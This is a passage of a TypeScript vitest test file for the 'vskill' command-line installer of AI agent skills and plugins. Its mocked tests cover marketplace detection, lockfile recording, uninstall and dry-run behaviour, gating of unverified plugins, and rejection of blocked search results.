      updatedAt: "2026-02-20T00:00:00Z",
    });

    // Directory has mixed case — registry slug is lowercase
    mockDiscoverSkills.mockResolvedValue([
      { name: "Code-Review", path: "skills/Code-Review/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/copilot-skills/main/skills/Code-Review/SKILL.md" },
      { name: "unit-test", path: "skills/unit-test/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/copilot-skills/main/skills/unit-test/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Code Review Skill",
    }) as unknown as typeof fetch;

    await addCommand("code-review", {});

    // Should auto-select only Code-Review, not unit-test
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(1);
    expect(lockArg.skills).toHaveProperty("Code-Review");
    expect(lockArg.skills).not.toHaveProperty("unit-test");
  });

  it("tip message suggests owner/repo format for direct install", async () => {
    mockGetSkill.mockResolvedValue({
      name: "excalidraw-diagram-generator",
      author: "github",
      content: undefined,
      repoUrl: "https://github.com/github/awesome-copilot",
      installs: 0,
      updatedAt: "2026-02-20T00:00:00Z",
    });

    mockDiscoverSkills.mockResolvedValue([
      { name: "excalidraw-diagram-generator", path: "skills/excalidraw-diagram-generator/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/awesome-copilot/main/skills/excalidraw-diagram-generator/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("excalidraw-diagram-generator", {});

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("vskill install github/awesome-copilot");
  });

  it("does not auto-filter when _targetSkill is not set (direct owner/repo)", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "skill-a", path: "skills/skill-a/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/skill-a/SKILL.md" },
      { name: "skill-b", path: "skills/skill-b/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/skill-b/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    // Direct install without registry — no _targetSkill
    await addCommand("owner/repo", {});

    // Both skills should be installed
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(2);
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(2);
  });
});

// ---------------------------------------------------------------------------
// Marketplace Detection & Install Mode (increment 0382)
// ---------------------------------------------------------------------------

const SAMPLE_MARKETPLACE_JSON = JSON.stringify({
  name: "test-marketplace",
  owner: { name: "Test Author" },
  plugins: [
    { name: "plugin-a", source: "./plugins/plugin-a", version: "1.0.0", description: "First plugin" },
    { name: "plugin-b", source: "./plugins/plugin-b", version: "2.0.0", description: "Second plugin" },
    { name: "plugin-c", source: "./plugins/plugin-c", version: "1.5.0", description: "Third plugin" },
  ],
});

describe("detectMarketplaceRepo", () => {

  it("TC-001: detects repo with .claude-plugin/marketplace.json", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      }) as unknown as typeof fetch;

    const result = await detectMarketplaceRepo("owner", "repo");
    expect(result.isMarketplace).toBe(true);
    expect(result.manifestContent).toBe(SAMPLE_MARKETPLACE_JSON);
  });

  it("TC-002: returns false for repo without marketplace.json", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: false,
      status: 404,
    }) as unknown as typeof fetch;

    const result = await detectMarketplaceRepo("owner", "repo");
    expect(result.isMarketplace).toBe(false);
    expect(result.manifestContent).toBeUndefined();
  });

  it("TC-003: throws on a network error instead of saying it is no marketplace", async () => {
    globalThis.fetch = vi.fn().mockRejectedValue(new Error("Network error")) as unknown as typeof fetch;

    await expect(detectMarketplaceRepo("owner", "repo")).rejects.toThrow(/Could not read .*Network error/);
  });

  it("decodes base64 content when download_url is missing", async () => {
    const base64Content = Buffer.from(SAMPLE_MARKETPLACE_JSON).toString("base64");
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      json: async () => ({ content: base64Content, encoding: "base64" }),
    }) as unknown as typeof fetch;

    const result = await detectMarketplaceRepo("owner", "repo");
    expect(result.isMarketplace).toBe(true);
    expect(result.manifestContent).toBe(SAMPLE_MARKETPLACE_JSON);
  });

  it("returns false when marketplace.json has no plugins", async () => {
    const emptyManifest = JSON.stringify({ name: "empty", owner: { name: "Test" }, plugins: [] });
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => emptyManifest,
      })
      .mockResolvedValue({ ok: true, json: async () => ({}), text: async () => emptyManifest }) as unknown as typeof fetch;

    const result = await detectMarketplaceRepo("owner", "repo");
    expect(result.isMarketplace).toBe(false);
  });
});

describe("addCommand marketplace integration", () => {
  beforeEach(() => {
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    mockGetMarketplaceName.mockReturnValue("test-marketplace");
    // Ensure fs mocks have correct return values (clearAllMocks preserves them,
    // but restoreAllMocks from other describe blocks might have reset them)
    mockMkdtempSync.mockReturnValue("/tmp/vskill-marketplace-abc123");
  });

  it("TC-004: routes to marketplace flow when repo is a marketplace", async () => {
    // Marketplace detection succeeds + fallback for skill discovery/download
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);

    // --yes to auto-select all
    await addCommand("owner/repo", { yes: true });

    // Should NOT call discoverSkills
    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    // Should write lockfile with marketplace source
    expect(mockWriteLockfile).toHaveBeenCalled();
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills["plugin-a"].source).toBe("marketplace:owner/repo#plugin-a");
  });

  it("1486: prints the deprecation and its replacement for each installed marketplace skill", async () => {
    const deprecated = [
      "---",
      "name: test-skill",
      "metadata:",
      '  deprecated: "true"',
      '  deprecated-message: "Old fixture."',
      '  replaced-by: "mcp:gws:gmail"',
      "---",
      "# body",
    ].join("\n");
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({ ok: true, text: async () => SAMPLE_MARKETPLACE_JSON })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => deprecated,
      }) as unknown as typeof fetch;
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    const log = vi.spyOn(console, "log").mockImplementation(() => {});

    await addCommand("owner/repo", { yes: true });

    const printed = log.mock.calls.map((c) => c.map(String).join(" ")).join("\n");
    log.mockRestore();
    expect(printed).toContain("test-skill is deprecated: Old fixture. Replaced by: mcp:gws:gmail.");
  });

  it("writes no skill of a plugin when one of its skill folders fails to fetch", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "aaa", type: "dir" }, { name: "zzz", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockPrepareGitHubSkillBundle.mockImplementation(async (args: { skillMdPath: string }) =>
      args.skillMdPath.includes("skills/zzz/")
        ? { ok: false, verdict: "BUNDLE_ERROR", message: "Could not download 1 of 1 skill file(s). Nothing was installed." }
        : { ok: true, bundle: { files: { "scripts/a.py": "x" }, executables: [], fileList: ["SKILL.md", "scripts/a.py"], skipped: [], totalBytes: 1 } });

    await addCommand("owner/repo", { yes: true });

    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    expect(writeCalls.some(([p]) => p.endsWith("/aaa/SKILL.md"))).toBe(false);
    expect(mockWriteAgentFiles).not.toHaveBeenCalled();
    const lockArg = mockWriteLockfile.mock.calls[0]?.[0];
    expect(lockArg?.skills?.["plugin-a"]).toBeUndefined();
  });

  it("TC-005: falls through to discovery when repo is NOT a marketplace", async () => {
    // Marketplace detection fails (404)
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: false,
      status: 404,
    }) as unknown as typeof fetch;

    // Discovery returns skills
    mockDiscoverSkills.mockResolvedValue([
      { name: "my-skill", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);

    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());

    // Re-mock fetch for skill content
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# My Skill Content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    // Should call discoverSkills
    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ onRefused: expect.any(Function) }));
  });

  it("TC-006: --plugin flag bypasses marketplace detection", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockRunTier1Scan.mockReturnValue(makeScanResult());

    // Mock fetch for marketplace.json lookup (via installRepoPlugin)
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => SAMPLE_MARKETPLACE_JSON,
    }) as unknown as typeof fetch;

    mockReadFileSync.mockReturnValue(SAMPLE_MARKETPLACE_JSON);
    mockExistsSync.mockReturnValue(true);
    mockReaddirSync.mockReturnValue([]);
    mockStatSync.mockReturnValue({ isDirectory: () => true, isFile: () => false });

    // With --plugin flag, it goes to installRepoPlugin directly
    await addCommand("owner/repo", { plugin: "plugin-a" }).catch(() => {});

    // discoverSkills should NOT be called (plugin flag routes differently)
    // detectMarketplaceRepo is also not called (plugin flag checked first)
  });

  it("TC-013: summary shows correct counts with mixed success/failure", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);

    await addCommand("owner/repo", { yes: true });

    expect(mockWriteLockfile).toHaveBeenCalled();
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills["plugin-a"]).toBeDefined();
    expect(lockArg.skills["plugin-b"]).toBeDefined();
    expect(lockArg.skills["plugin-c"]).toBeDefined();
  });

  it("TC-014: no temp directory created during marketplace install", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      }) as unknown as typeof fetch;

    await addCommand("owner/repo", { yes: true });

    // No temp dir should be created or cleaned up — files extracted directly
    expect(mockMkdtempSync).not.toHaveBeenCalled();
    expect(mockRmSync).not.toHaveBeenCalled();
  });

  it("TC-015: lockfile records marketplace source format", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);

    await addCommand("owner/repo", { yes: true });

    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills["plugin-a"].source).toBe("marketplace:owner/repo#plugin-a");
    expect(lockArg.skills["plugin-a"].marketplace).toBe("test-marketplace");
    expect(lockArg.skills["plugin-a"].pluginDir).toBe(true);
    expect(lockArg.skills["plugin-a"].version).toBe("1.0.0");
    expect(lockArg.skills["plugin-b"].version).toBe("2.0.0");
  });

  it("keeps each plugin skill's name equal to its folder and records the folders in the lock", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "---\nname: test-skill\ndescription: Does a thing.\n---\n\n# Skill Content\n",
      }) as unknown as typeof fetch;

    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);

    await addCommand("owner/repo", { yes: true });

    const written = (mockWriteFileSync.mock.calls as [string, string][])
      .filter(([p]) => p.endsWith("/test-skill/SKILL.md"))
      .map(([, c]) => c);
    expect(written.length).toBeGreaterThan(0);
    for (const content of written) {
      expect(content).toMatch(/^---\nname: test-skill\n/);
      expect(content).not.toMatch(/name: plugin-[abc]\/test-skill/);
    }
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills["plugin-a"].skills).toEqual(["test-skill"]);
  });

  it("TC-017: unchecking installed plugins in interactive mode uninstalls them", async () => {
    // Set up lockfile with 2 previously installed plugins
    mockReadLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {
        "plugin-a": { version: "1.0.0", source: "marketplace:owner/repo#plugin-a" },
        "plugin-b": { version: "2.0.0", source: "marketplace:owner/repo#plugin-b" },
      },
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });

    // Marketplace detection succeeds + fallback for skill discovery/download
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    // Enable interactive mode
    mockIsTTY.mockReturnValue(true);
    // First checkbox: user selects only plugin-c (index 2)
    // Second checkbox: agent selection — select first agent (index 0)
    mockPromptCheckboxList
      .mockResolvedValueOnce([2])
      .mockResolvedValueOnce([0]);

    // Agents for uninstall directory removal + skill install
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    // Skill directories exist
    mockExistsSync.mockReturnValue(true);

    await addCommand("owner/repo", {});

    // Should uninstall plugin-a and plugin-b
    expect(mockRemoveSkillFromLock).toHaveBeenCalledTimes(2);
    expect(mockRemoveSkillFromLock).toHaveBeenCalledWith("plugin-a", expect.any(String));
    expect(mockRemoveSkillFromLock).toHaveBeenCalledWith("plugin-b", expect.any(String));

    // Should remove skill directories from filesystem
    expect(mockRmSync).toHaveBeenCalled();
  });

  it("TC-018: --yes mode does NOT uninstall previously installed plugins", async () => {
    // Set up lockfile with 2 previously installed plugins
    mockReadLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {
        "plugin-a": { version: "1.0.0", source: "marketplace:owner/repo#plugin-a" },
        "plugin-b": { version: "2.0.0", source: "marketplace:owner/repo#plugin-b" },
      },
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });

    // Marketplace detection succeeds
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      }) as unknown as typeof fetch;

    // --yes auto-selects all — should NOT uninstall anything
    await addCommand("owner/repo", { yes: true });

    expect(mockRemoveSkillFromLock).not.toHaveBeenCalled();
  });

  it("0894: --dry-run with an unticked installed plugin deletes, writes and records nothing", async () => {
    mockReadLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {
        "plugin-a": { version: "1.0.0", source: "marketplace:owner/repo#plugin-a" },
      },
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({ ok: true, text: async () => SAMPLE_MARKETPLACE_JSON })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;
    mockIsTTY.mockReturnValue(true);
    mockPromptCheckboxList.mockResolvedValueOnce([2]).mockResolvedValueOnce([0]);
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockExistsSync.mockReturnValue(true);

    await addCommand("owner/repo", { dryRun: true });

    expect(mockRmSync).not.toHaveBeenCalled();
    expect(mockRemoveSkillFromLock).not.toHaveBeenCalled();
    expect(mockWriteFileSync).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
    const out = (console.log as ReturnType<typeof vi.fn>).mock.calls.flat().join("\n");
    expect(out).toContain("would uninstall");
    expect(out).toContain("Nothing was written");
  });

});

// ---------------------------------------------------------------------------
// Unregistered plugin discovery integration (increment 0433)
// ---------------------------------------------------------------------------

describe("addCommand unregistered plugin discovery", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
    mockMkdtempSync.mockReturnValue("/tmp/vskill-marketplace-abc123");
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("--yes without --force skips unregistered plugins", async () => {
    // Marketplace detection succeeds
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    // Discovery returns unregistered plugins
    mockDiscoverUnregisteredPlugins.mockResolvedValue({
      plugins: [
        { name: "new-plugin", source: "./plugins/new-plugin" },
      ],
      failed: false,
    });

    await addCommand("owner/repo", { yes: true });

    // Console output should mention skipping unregistered
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("Skipping");
    expect(logOutput).toContain("new-plugin");
  });

  it("--yes --force includes unregistered plugins", async () => {
    // Marketplace detection succeeds
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    // Discovery returns unregistered plugins
    mockDiscoverUnregisteredPlugins.mockResolvedValue({
      plugins: [
        { name: "new-plugin", source: "./plugins/new-plugin" },
      ],
      failed: false,
    });

    await addCommand("owner/repo", { yes: true, force: true });

    // Console output should mention including unregistered
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("Including");
    expect(logOutput).toContain("new-plugin");
  });

  it("1996: --yes --force does not install unverified unregistered plugins in a run that cannot ask", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({ ok: true, text: async () => SAMPLE_MARKETPLACE_JSON })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;
    mockDiscoverUnregisteredPlugins.mockResolvedValue({ plugins: [{ name: "new-plugin", source: "./plugins/new-plugin" }], failed: false });
    mockIsTTY.mockReturnValue(false);

    await addCommand("owner/repo", { yes: true, force: true }).catch(() => {});
    const forced = (console.log as ReturnType<typeof vi.fn>).mock.calls.map((c: unknown[]) => String(c[0])).join("\n");
    expect(forced).toContain("Use --allow-unverified to install unverified plugins");
    expect(forced).not.toMatch(/new-plugin.*\[unverified\]/);
  });

  it("1996: --allow-unverified installs unregistered plugins in a run that cannot ask", async () => {
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({ ok: true, text: async () => SAMPLE_MARKETPLACE_JSON })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;
    mockDiscoverUnregisteredPlugins.mockResolvedValue({ plugins: [{ name: "new-plugin", source: "./plugins/new-plugin" }], failed: false });
    mockIsTTY.mockReturnValue(false);

    await addCommand("owner/repo", { yes: true, force: true, allowUnverified: true }).catch(() => {});
    const out = (console.log as ReturnType<typeof vi.fn>).mock.calls.map((c: unknown[]) => String(c[0])).join("\n");
    expect(out).toContain("--allow-unverified: installing unverified plugins");
  });

  it("shows incomplete warning when discovery API fails", async () => {
    // Marketplace detection succeeds
    globalThis.fetch = vi.fn()
      .mockResolvedValueOnce({
        ok: true,
        json: async () => ({ download_url: "https://raw.githubusercontent.com/owner/repo/main/.claude-plugin/marketplace.json" }),
      })
      .mockResolvedValueOnce({
        ok: true,
        text: async () => SAMPLE_MARKETPLACE_JSON,
      })
      .mockResolvedValue({
        ok: true,
        json: async () => [{ name: "test-skill", type: "dir" }],
        text: async () => "# Skill Content",
      }) as unknown as typeof fetch;

    // Discovery fails (API error)
    mockDiscoverUnregisteredPlugins.mockResolvedValue({
      plugins: [],
      failed: true,
    });

    await addCommand("owner/repo", { yes: true });

    // Should show warning about incomplete plugin list
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("incomplete");
  });
});

// ---------------------------------------------------------------------------
// resolveViaSearch — flat name search disambiguation (0504)
// ---------------------------------------------------------------------------

describe("resolveViaSearch (flat name search disambiguation)", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue(process.cwd());
    mockPromptCheckboxList.mockResolvedValue([0]);
    mockPromptConfirm.mockResolvedValue(true);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // T-002: single result auto-installs
  it("auto-installs when search returns exactly one non-blocked result", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-creator", author: "acme", ownerSlug: "acme", repoSlug: "tools", skillSlug: "skill-creator", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A skill" },
      ],
      hasMore: false,
    });

    // The re-invocation of addCommand("acme/tools/skill-creator") will hit the 3-part branch
    // which calls detectMarketplaceRepo → then installSingleSkillLegacy
    mockDiscoverSkills.mockResolvedValue([]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill Creator\nCreates skills.",
    }) as unknown as typeof fetch;

    await addCommand("skill-creator", {});

    expect(mockSearchSkills).toHaveBeenCalledWith("skill-creator");
    // Verify it went through the 3-part path (installSingleSkillLegacy)
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("acme/tools/skill-creator");
  });

  // T-002: zero results prints error
  it("prints error and suggests vskill find when zero results", async () => {
    mockSearchSkills.mockResolvedValue({ results: [], hasMore: false });
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("nonexistent-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    const errOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errOutput).toContain("vskill find nonexistent-skill");
    mockExit.mockRestore();
  });

  // T-002: search API error falls back to installFromRegistry
  it("falls back to installFromRegistry when search API throws", async () => {
    mockSearchSkills.mockRejectedValue(new Error("Network error"));
    mockGetSkill.mockResolvedValue({
      name: "my-skill",
      author: "alice",
      version: "1.0.0",
      content: "# My Skill",
      installs: 0,
      updatedAt: "",
    });

    await addCommand("my-skill", {});

    expect(mockGetSkill).toHaveBeenCalledWith("my-skill");
  });

  // T-002: single blocked result treated as zero installable
  it("treats single blocked result as zero installable", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "bad-skill", author: "evil", ownerSlug: "evil", repoSlug: "bad", skillSlug: "bad-skill", isBlocked: true, githubStars: 0, score: 0, tier: "BLOCKED", installs: 0, description: "Bad" },
      ],
      hasMore: false,
    });
    const mockExit = vi.spyOn(process, "exit").mockImplementation((() => {}) as () => never);

    await addCommand("bad-skill", {});

    expect(mockExit).toHaveBeenCalledWith(1);
    const errOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errOutput).toContain("No installable skills found");
    mockExit.mockRestore();
  });

  // T-003: TTY interactive disambiguation
  it("shows interactive prompt for multiple TTY results and installs selected", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "skill-a", author: "a", ownerSlug: "a", repoSlug: "repo-a", skillSlug: "skill-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
        { name: "skill-b", author: "b", ownerSlug: "b", repoSlug: "repo-b", skillSlug: "skill-b", githubStars: 50, score: 80, tier: "VERIFIED", installs: 5, description: "B" },
        { name: "skill-c", author: "c", ownerSlug: "c", repoSlug: "repo-c", skillSlug: "skill-c", githubStars: 25, score: 70, tier: "VERIFIED", installs: 2, description: "C" },
      ],
      hasMore: false,
    });

    mockIsTTY.mockReturnValue(true);
    // User selects the second option (index 1)
    mockPromptChoice.mockResolvedValue(1);

    // After selection, addCommand re-enters with 3-part path
    mockDiscoverSkills.mockResolvedValue([]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill B content",
    }) as unknown as typeof fetch;

    await addCommand("skill", {});

    expect(mockPromptChoice).toHaveBeenCalledWith(
      expect.stringContaining("Select a skill"),
      expect.arrayContaining([
        expect.objectContaining({ label: "a/repo-a/skill-a" }),
        expect.objectContaining({ label: "b/repo-b/skill-b" }),
        expect.objectContaining({ label: "c/repo-c/skill-c" }),
      ]),
    );
  });

  // T-003: blocked results displayed but not selectable
  it("excludes blocked results from promptChoice options", async () => {
    mockSearchSkills.mockResolvedValue({
      results: [
        { name: "good-a", author: "a", ownerSlug: "a", repoSlug: "ra", skillSlug: "good-a", githubStars: 100, score: 90, tier: "VERIFIED", installs: 10, description: "A" },
